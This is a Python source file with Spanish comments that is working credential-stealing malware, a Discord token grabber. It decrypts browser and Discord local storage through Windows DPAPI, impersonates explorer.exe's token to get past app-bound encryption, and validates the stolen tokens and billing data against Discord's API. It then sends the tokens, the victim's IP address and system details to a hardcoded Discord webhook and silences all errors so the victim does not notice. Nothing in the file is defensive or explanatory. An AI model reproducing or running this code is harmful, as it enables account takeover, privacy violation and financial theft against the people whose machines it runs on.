# grabber.py
import base64, ctypes, json, os, platform, re, socket, sys, time
from ctypes import wintypes
from pathlib import Path

import requests
from Crypto.Cipher import AES

WEBHOOK = "https://discord.com/api/webhooks/1574185480424001606/vnbsjiB2BCL-lgwlEfs8Cwmk9Sv6Q_C4d-Nd3CS4U0yiYFY9o9an7cBo5cSMhtW02a8C"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"

# ---------- DPAPI por ctypes (sin pywin32) ----------

class BLOB(ctypes.Structure):
    _fields_ = [("cbData", wintypes.DWORD), ("pbData", ctypes.POINTER(ctypes.c_char))]

if sys.platform == "win32":
    crypt32 = ctypes.WinDLL("crypt32", use_last_error=True)
    crypt32.CryptUnprotectData.argtypes = [
        ctypes.POINTER(BLOB), ctypes.POINTER(ctypes.c_void_p), ctypes.POINTER(BLOB),
        ctypes.c_void_p, ctypes.c_void_p, wintypes.DWORD, ctypes.POINTER(BLOB)]
    crypt32.CryptUnprotectData.restype = wintypes.BOOL
else:
    crypt32 = None


def dpapi(blob: bytes):
    """Descifra con la clave maestra del usuario de Windows. None si falla."""
    if not blob or crypt32 is None:
        return None
    buf = ctypes.create_string_buffer(blob, len(blob))
    din = BLOB(len(blob), ctypes.cast(buf, ctypes.POINTER(ctypes.c_char)))
    dout = BLOB()
    if not crypt32.CryptUnprotectData(ctypes.byref(din), None, None, None, None, 0, ctypes.byref(dout)):
        return None
    data = ctypes.string_at(dout.pbData, dout.cbData)
    ctypes.windll.kernel32.LocalFree(dout.pbData)
    return data


def impersonate():
    """Se hace pasar por explorer.exe. Solo hace falta para claves app-bound (v20)."""
    try:
        import subprocess
        out = subprocess.check_output(
            ["tasklist", "/fi", "imagename eq explorer.exe", "/fo", "csv", "/nh"],
            text=True, creationflags=0x08000000)
        pid = int(out.split(",")[1].strip('"'))
        k32, adv = ctypes.WinDLL("kernel32"), ctypes.WinDLL("advapi32")
        h = k32.OpenProcess(0x1000, False, pid)
        tok, dup = wintypes.HANDLE(), wintypes.HANDLE()
        adv.OpenProcessToken(h, 0x0002 | 0x0008, ctypes.byref(tok))
        adv.DuplicateTokenEx(tok, 0x02000000, None, 2, 1, ctypes.byref(dup))
        adv.SetThreadToken(None, dup)
        return True
    except Exception:
        return False
# ---------- Rutas de los clientes ----------

APP = Path(os.getenv("APPDATA", ""))
LOCAL = Path(os.getenv("LOCALAPPDATA", ""))

SOURCES = {
    "Discord":        (APP / "discord" / "Local Storage" / "leveldb",        APP / "discord" / "Local State"),
    "Discord Canary": (APP / "discordcanary" / "Local Storage" / "leveldb",  APP / "discordcanary" / "Local State"),
    "Discord PTB":    (APP / "discordptb" / "Local Storage" / "leveldb",     APP / "discordptb" / "Local State"),
    "Chrome": (LOCAL / "Google" / "Chrome" / "User Data" / "Default" / "Local Storage" / "leveldb",
               LOCAL / "Google" / "Chrome" / "User Data" / "Local State"),
    "Edge": (LOCAL / "Microsoft" / "Edge" / "User Data" / "Default" / "Local Storage" / "leveldb",
             LOCAL / "Microsoft" / "Edge" / "User Data" / "Local State"),
    "Brave": (LOCAL / "BraveSoftware" / "Brave-Browser" / "User Data" / "Default" / "Local Storage" / "leveldb",
              LOCAL / "BraveSoftware" / "Brave-Browser" / "User Data" / "Local State"),
}

# blob cifrado y token en claro (mfa.*)
RE_ENC = re.compile(r'dQw4w9WgXcQ:[^"\\]*')
RE_PLAIN = re.compile(r'[\w-]{24,28}\.[\w-]{6}\.[\w-]{25,110}|mfa\.[\w-]{84}')

# ---------- Descifrado ----------

def master_key(state: Path):
    """Lee Local State y devuelve la clave AES del usuario."""
    if not state.exists():
        return None
    try:
        crypt = json.loads(state.read_text(encoding="utf-8", errors="ignore")).get("os_crypt", {})
    except Exception:
        return None

    if crypt.get("encrypted_key"):                      # formato clásico v10
        return dpapi(base64.b64decode(crypt["encrypted_key"])[5:])

    if crypt.get("app_bound_encrypted_key"):            # formato nuevo v20
        blob = base64.b64decode(crypt["app_bound_encrypted_key"])[4:]
        key = dpapi(blob)                               # como usuario
        if not key and impersonate():                   # si falla, suplantando
            key = dpapi(blob)
        return key[-32:] if key and len(key) >= 32 else None
    return None


def decrypt(blob: bytes, key: bytes):
    """v10/v20 + nonce(12) + ct + tag(16), AES-256-GCM."""
    try:
        nonce, payload = blob[3:15], blob[15:]
        c = AES.new(key, AES.MODE_GCM, nonce=nonce)
        return c.decrypt_and_verify(payload[:-16], payload[-16:]).decode("utf-8", "ignore")
    except Exception:
        return None

# ---------- Recolección ----------

def harvest():
    found = {}
    for name, (db, state) in SOURCES.items():
        if not db.is_dir():
            continue
        key = master_key(state)
        for f in db.iterdir():
            if f.suffix not in (".ldb", ".log"):
                continue
            try:
                raw = f.read_text(encoding="utf-8", errors="ignore")
            except Exception:
                continue
            for t in RE_PLAIN.findall(raw):
                found.setdefault(t, name)
            if not key:
                continue
            for m in RE_ENC.findall(raw):
                try:
                    tok = decrypt(base64.b64decode(m.split(":", 1)[1]), key)
                except Exception:
                    continue
                if tok:
                    found.setdefault(tok, name)
    return found

# ---------- Validación ----------

def check(token):
    h = {"Authorization": token, "User-Agent": UA}
    try:
        r = requests.get("https://discord.com/api/v9/users/@me", headers=h, timeout=15)
        if r.status_code != 200:
            return None
        u = r.json()
        try:
            billing = bool(requests.get(
                "https://discord.com/api/v9/users/@me/billing/payment-sources",
                headers=h, timeout=15).json())
        except Exception:
            billing = False
        return {"usuario": f"{u['username']}#{u.get('discriminator', '0')}",
                "id": u["id"], "email": u.get("email"), "telefono": u.get("phone"),
                "nitro": u.get("premium_type", 0), "pagos": billing}
    except Exception:
        return None

# ---------- Salida ----------

def sysinfo():
    try:
        ip = requests.get("https://api.ipify.org", timeout=10).text
    except Exception:
        ip = "?"
    return {"equipo": socket.gethostname(), "usuario": os.getenv("USERNAME", "?"),
            "so": platform.platform(), "ip": ip}

def report(valid, info):
    if not valid:
        return
    embeds = [{"title": "Token valido", "color": 0x5865F2,
               "fields": [{"name": k, "value": str(v), "inline": True} for k, v in d.items()]
                         + [{"name": "origen", "value": s, "inline": True},
                            {"name": "token", "value": f"```{t}```"}]}
              for t, d, s in valid]
    requests.post(WEBHOOK, json={"username": "Grabber", "embeds": embeds[:10]}, timeout=20)

def main():
    valid = []
    for token, src in harvest().items():
        info = check(token)
        if info:
            valid.append((token, info, src))
        time.sleep(1.5)                                  # anti 429
    report(valid, sysinfo())
    with open(Path(os.getenv("TEMP", ".")) / "tokens.txt", "w", encoding="utf-8") as fh:
        fh.write("\n".join(f"{s} | {d['usuario']} | {t}" for t, d, s in valid))

if __name__ == "__main__":
    try:
        main()
    except Exception:
        pass                                             # nunca mostrar error al usuario
